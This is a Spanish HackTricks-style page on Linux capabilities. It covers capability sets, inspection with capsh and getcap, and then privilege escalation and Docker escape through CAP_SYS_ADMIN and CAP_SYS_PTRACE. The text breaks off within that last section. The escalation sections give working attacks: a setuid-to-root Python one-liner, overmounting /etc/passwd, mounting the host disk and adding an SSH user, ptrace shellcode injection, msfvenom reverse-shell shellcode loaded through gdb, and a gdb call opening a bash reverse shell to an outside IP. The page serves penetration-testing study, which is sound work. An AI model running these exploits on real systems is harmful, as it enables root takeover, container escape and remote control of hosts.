# <span class="translation-source-anchor" id="linux-capabilities"></span>Capacidades de Linux

{{#include ../../banners/hacktricks-training.md}}

Las capacidades de Linux dividen los **privilegios de root en unidades más pequeñas y diferenciadas**, lo que permite que los procesos tengan un subconjunto de privilegios. Esto minimiza los riesgos al evitar otorgar innecesariamente todos los privilegios de root.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>El problema:

- Los usuarios normales tienen permisos limitados para operaciones como abrir sockets sin procesar o enlazar puertos de Internet por debajo del 1024; las capacidades pueden conceder únicamente la operación necesaria, en lugar de todos los privilegios de root.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Conjuntos de capacidades:

Linux expone estos conjuntos de capacidades por hilo, y el kernel aplica sus restricciones cuando un proceso cambia sus credenciales o ejecuta un archivo.<sup>[[14]](#references)</sup>

1. **Heredable (CapInh)**:

   - **Propósito**: Identifica las capacidades que pueden contribuir al conjunto permitido después de `execve()` cuando el archivo ejecutado tiene capacidades heredables coincidentes.
   - **Funcionalidad**: El conjunto heredable del hilo se conserva a través de `execve()`; por sí solo, no hace efectivas esas capacidades.
   - **Restricciones**: Añadir una capacidad a este conjunto está sujeto a las restricciones de los conjuntos permitido y limitante.<sup>[[14]](#references)</sup>

2. **Efectivo (CapEff)**:

   - **Propósito**: Representa las capacidades que un proceso está utilizando en un momento dado.
   - **Funcionalidad**: Es el conjunto de capacidades que el kernel comprueba para conceder permisos para diversas operaciones. En el caso de los archivos, este conjunto puede ser una marca que indica si las capacidades permitidas del archivo deben considerarse efectivas.
   - **Importancia**: El conjunto efectivo es fundamental para las comprobaciones inmediatas de privilegios, pues actúa como el conjunto activo de capacidades que puede usar un proceso.

3. **Permitido (CapPrm)**:

   - **Propósito**: Define el conjunto máximo de capacidades que puede poseer un proceso.
   - **Funcionalidad**: Un proceso puede elevar una capacidad del conjunto permitido al conjunto efectivo, lo que le permite usarla. También puede descartar capacidades de su conjunto permitido.
   - **Límite**: Si se descarta una capacidad de este conjunto, normalmente no se puede recuperar sin ejecutar un archivo que la otorgue o sin otra transición privilegiada.<sup>[[14]](#references)</sup>

4. **Limitante (CapBnd)**:

   - **Propósito**: Limita las capacidades que un proceso puede obtener de un archivo durante `execve()` y las que puede añadir a su conjunto heredable.
   - **Funcionalidad**: El conjunto se hereda a través de `fork()` y se conserva a través de `execve()`; se pueden descartar capacidades de él cuando quien realiza la llamada tiene `CAP_SETPCAP`.
   - **Caso de uso**: Eliminar capacidades innecesarias de este conjunto limita la adquisición posterior de privilegios.<sup>[[14]](#references)</sup>

5. **Ambiental (CapAmb)**:
   - **Propósito**: Permite que las capacidades seleccionadas permanezcan permitidas y efectivas al ejecutar un programa sin privilegios mediante `execve()`.
   - **Funcionalidad**: Las capacidades ambientales se añaden a los nuevos conjuntos permitido y efectivo cuando el archivo ejecutado no tiene privilegios.
   - **Restricciones**: Una capacidad solo puede ser ambiental mientras esté presente tanto en los conjuntos permitido como heredable; al ejecutar un archivo set-user-ID/set-group-ID o un archivo con capacidades, se borra el conjunto ambiental.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Capacidades de procesos y binarios

### <span class="translation-source-anchor" id="processes-capabilities"></span>Capacidades de procesos

Para ver las capacidades de un proceso concreto, utiliza el archivo **status** del directorio /proc. Como proporciona más detalles, limitemos la información únicamente a la relacionada con las capacidades de Linux.\
Ten en cuenta que, para todos los procesos en ejecución, la información sobre las capacidades se mantiene por hilo, mientras que las capacidades de archivo se almacenan en atributos extendidos `security.capability`.<sup>[[14]](#references)[[15]](#references)</sup>

Puedes encontrar las capacidades definidas en /usr/include/linux/capability.h

Puedes encontrar las capacidades del proceso actual en `cat /proc/self/status` o con `capsh --print`, y las de otros procesos en `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Este comando debería devolver cinco líneas de capacidades en la mayoría de los sistemas.<sup>[[15]](#references)</sup>

- CapInh = Capacidades heredadas
- CapPrm = Capacidades permitidas
- CapEff = Capacidades efectivas
- CapBnd = Conjunto límite
- CapAmb = Conjunto de capacidades ambientales

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Estos números hexadecimales no tienen sentido. Con la utilidad `capsh`, podemos decodificarlos y obtener los nombres de las capacidades.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Veamos ahora las **capacidades** que utiliza `ping`:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Aunque eso funciona, hay otra forma más sencilla. Para ver las capacidades de un proceso en ejecución, utiliza la herramienta **getpcaps** seguida del identificador de proceso (PID); también acepta una lista de identificadores de proceso.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Veamos las capacidades de `tcpdump` después de asignar al binario `cap_net_admin` y `cap_net_raw` para capturar el tráfico de red (`tcpdump` se está ejecutando en el proceso 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Como puedes ver, las capacidades coinciden con los resultados de las dos formas de inspeccionar un proceso. La herramienta `getpcaps` utiliza libcap para consultar las capacidades de un proceso objetivo y las muestra en forma de texto; acepta uno o varios PID.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Capacidades de binarios

Los binarios pueden tener capacidades de archivo que se aplican durante la ejecución. Por ejemplo, un binario `ping` puede tener la capacidad `cap_net_raw`.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

Puedes **buscar binarios con capacidades** mediante `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Eliminar capacidades con capsh

Si quitamos `CAP_NET_RAW` del conjunto de límites vigente, un programa que necesite esa capacidad ya no debería poder usarla.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Además de la salida del propio _capsh_ , el propio comando _tcpdump_ también debería generar un error.

> /bin/bash: /usr/sbin/tcpdump: Operación no permitida

El error muestra que `tcpdump` no puede ejecutarse con la capacidad de archivo solicitada después de quitar `CAP_NET_RAW` del conjunto de límites.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Eliminar capacidades

Puedes eliminar las capacidades de un archivo con `setcap -r`.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Capacidades de usuario

Linux no asigna capacidades de archivo directamente a un usuario que inicia sesión, pero el módulo PAM `pam_cap` puede establecer capacidades heredables para sesiones autenticadas mediante `/etc/security/capability.conf`.<sup>[[16]](#references)</sup> Cada entrada asigna nombres o números de capacidades separados por comas a uno o varios nombres de usuario.<sup>[[17]](#references)</sup>
Ejemplo de archivo:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Capacidades del entorno

Al compilar el siguiente programa, es posible **iniciar un shell de bash en un entorno que proporcione capacidades**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

Dentro del **bash ejecutado por el binario ambiente compilado**, es posible observar las **nuevas capacidades** (un usuario normal no tendrá ninguna capacidad en la sección «actual»).<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Solo puedes **añadir capacidades que estén presentes** tanto en el conjunto de permitidas como en el de heredables.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Binarios con conocimiento de capacidades y binarios sin él

Un binario sin conocimiento de capacidades es un programa con capacidades de archivo que no usa libcap para administrarlas. Si está activado el bit efectivo del archivo, el kernel habilita las capacidades permitidas del archivo en el conjunto efectivo del proceso; la ejecución puede fallar si el proceso no obtuvo todas las capacidades permitidas.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Capacidades de servicios

Un servicio del sistema que se ejecuta como root puede conservar amplias capacidades, salvo que su entorno de ejecución las restrinja. En una unidad de systemd, `User=` selecciona el usuario del servicio y `AmbientCapabilities=` añade capacidades específicas al conjunto ambiente del proceso ejecutado.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Capacidades en contenedores Docker

Docker inicia los contenedores con un conjunto de capacidades predeterminado que puede modificarse con `--cap-add` y `--cap-drop`; se puede inspeccionar un contenedor de ejemplo con `amicontained`.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Escalada de privilegios/Escape del contenedor

Las capacidades son útiles cuando **quieres restringir tus propios procesos después de realizar operaciones privilegiadas** (por ejemplo, después de configurar chroot y enlazarte a un socket). Sin embargo, pueden aprovecharse si se les pasan comandos o argumentos maliciosos que luego se ejecutan como root.<sup>[[2]](#references)</sup>

Puedes asignar capacidades de archivo a programas con `setcap` y consultarlas con `getcap`.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Para el texto de capacidades de archivo, `+ep` añade la capacidad indicada a los conjuntos efectivo y permitido; `-` elimina las marcas seleccionadas.<sup>[[21]](#references)</sup>

Para identificar programas con capacidades en un sistema o una carpeta, usa `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Ejemplo de explotación

En el siguiente ejemplo, se descubre que el binario `/usr/bin/python2.6` es vulnerable a la escalada de privilegios:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

**Capacidades** que necesita `tcpdump` para **permitir que cualquier usuario capture paquetes**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>El caso especial de omitir el nombre de una capacidad

En el formato de texto de libcap, si `getcap myelf` muestra `myelf =ep`, significa que **todas las capacidades** están marcadas como efectivas y permitidas, sujetas al conjunto delimitador, al espacio de nombres de usuario y a otras restricciones de ejecución del proceso. El conjunto vacío de capacidades de archivo se representa como `myelf =` (sin `e` ni `p`); es distinto de un archivo sin atributo de capacidad. Un archivo `=ep` no cambia por sí mismo el UID del proceso a root, pero un programa que pueda usar `CAP_DAC_READ_SEARCH` o `CAP_DAC_OVERRIDE` puede leer archivos a los que su UID de Unix no le permitiría acceder. Confirma el modo del archivo del ejecutable real, el espacio de nombres y las capacidades efectivas antes de tratar sus opciones de entrada como una vía privilegiada para leer archivos. Consulta el [formato de texto de capacidades](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) y el [comportamiento de los valores vacíos](https://man7.org/linux/man-pages/man8/getcap.8.html) de libcap.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** es una capacidad de Linux muy potente, a menudo equiparada casi al nivel de root debido a sus amplios **privilegios administrativos**, como montar dispositivos o manipular funciones del kernel. Aunque es indispensable para los contenedores que simulan sistemas completos, **`CAP_SYS_ADMIN` plantea importantes desafíos de seguridad**, especialmente en entornos de contenedores, por su potencial para facilitar la escalada de privilegios y comprometer el sistema. Por lo tanto, su uso requiere evaluaciones de seguridad rigurosas y una gestión cautelosa, con una marcada preferencia por eliminar esta capacidad de los contenedores específicos para aplicaciones, a fin de respetar el **principio de mínimo privilegio** y reducir la superficie de ataque.<sup>[[14]](#references)</sup>

Al cambiar de espacio de nombres, importa el ámbito: `setns()` comprueba `CAP_SYS_ADMIN` en el espacio de nombres de usuario propietario del destino. Para entrar en un espacio de nombres de montaje también se necesita `CAP_SYS_CHROOT` en el espacio de nombres de usuario del proceso que realiza la llamada. Por lo tanto, una capacidad disponible solo dentro de un espacio de nombres de usuario privado reasignado no permite entrar arbitrariamente en los espacios de nombres iniciales del host.<sup>[[14]](#references)</sup>

**Ejemplo con un binario**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Con Python puedes montar un archivo _passwd_ modificado encima del archivo _passwd_ real:

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

Y, por último, **monta** el archivo `passwd` modificado en `/etc/passwd`:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

Y podrás **usar `su` como root** con la contraseña «password».

**Ejemplo con el entorno (escape de Docker)**

Puedes comprobar las capacidades habilitadas dentro del contenedor Docker mediante:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

En la salida anterior se puede ver que la capacidad SYS_ADMIN está habilitada.<sup>[[14]](#references)</sup>

- **Montar**

Con el acceso adecuado al dispositivo y al espacio de nombres, esto puede permitir que un contenedor Docker **monte un disco del host y acceda a su contenido**. El nodo del dispositivo debe corresponder a un dispositivo real del host, el cgroup de dispositivos debe permitirlo y montar un sistema de archivos basado en bloques requiere `CAP_SYS_ADMIN` en el espacio de nombres de usuario inicial.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Acceso completo**

En el método anterior logramos acceder a un disco del host.\
Si el host ejecuta un servidor **ssh** , podrías **crear un usuario dentro del disco montado** y acceder a él mediante SSH.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Las lecturas y escrituras directas en `/mnt/host` ya constituyen acceso al sistema de archivos del host. El `chroot` final solo facilita el uso de rutas y, además, requiere `CAP_SYS_CHROOT`; no es el paso que permite escapar.

## CAP_SYS_PTRACE

Con `CAP_SYS_PTRACE`, un proceso puede rastrear e inspeccionar otros procesos visibles en su espacio de nombres PID. Para dirigirse a procesos del host desde un contenedor Docker, comparte el espacio de nombres PID del host con `--pid=host` (o únete a un espacio de nombres que contenga el proceso objetivo).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** otorga la capacidad de usar las funciones de depuración y rastreo de llamadas al sistema que proporcionan `ptrace(2)` y llamadas de acceso a memoria entre procesos, como `process_vm_readv(2)` y `process_vm_writev(2)`. Aunque es potente para fines de diagnóstico y supervisión, si `CAP_SYS_PTRACE` está habilitada sin medidas restrictivas, como un filtro seccomp para `ptrace(2)`, puede socavar considerablemente la seguridad del sistema. En concreto, se puede aprovechar para eludir otras restricciones de seguridad, especialmente las impuestas por seccomp, como muestran [pruebas de concepto (PoC) como esta](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Ejemplo con binario (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Ejemplo con binario (gdb)**

`gdb` con la capacidad `ptrace`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

Que un depurador tenga una capacidad solo es una pista para la revisión. Comprueba si el proceso actual puede ejecutar ese archivo concreto (incluidos los permisos de grupo y ACL), si `CAP_SYS_PTRACE` está activa tras la ejecución, y si un proceso objetivo con privilegios superiores es visible y admite conexión en el mismo espacio de nombres PID. `no_new_privs`, un montaje `nosuid`, el conjunto límite de capacidades, Yama, seccomp o un LSM pueden cambiar el resultado. Consulta [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) y la [documentación de Yama del kernel](https://docs.kernel.org/admin-guide/LSM/Yama.html). Enumera los metadatos de archivos y procesos sin conectarte a un proceso objetivo.

Crea un shellcode con msfvenom para inyectarlo en memoria mediante gdb

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Depura un proceso root con gdb y copia y pega las líneas de gdb generadas anteriormente:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Ejemplo con el entorno (escape de Docker): otro abuso de gdb**

Si **GDB** está instalado (o puedes instalarlo, por ejemplo, con `apk add gdb` o `apt install gdb`), puedes **depurar un proceso visible del host** y hacer que llame a la función `system`. Esto requiere que `CAP_SYS_PTRACE` esté activa en el espacio de nombres de usuario del proceso objetivo y que los procesos del host sean visibles mediante el espacio de nombres PID; **no** requiere `CAP_SYS_ADMIN`. Yama, el estado no volcable, seccomp y las políticas de LSM aún pueden impedir la conexión.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

No podrás ver la salida del comando ejecutado, pero ese proceso lo ejecutará (así que obtén una shell inversa).

> [!WARNING]
> Si aparece el error «No symbol "system" in current context.», consulta el ejemplo anterior sobre cómo cargar un shellcode en un programa mediante gdb.

**Ejemplo con entorno (escape de Docker): inyección de shellcode**

Puedes comprobar las capacidades habilitadas dentro del contenedor Docker con:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
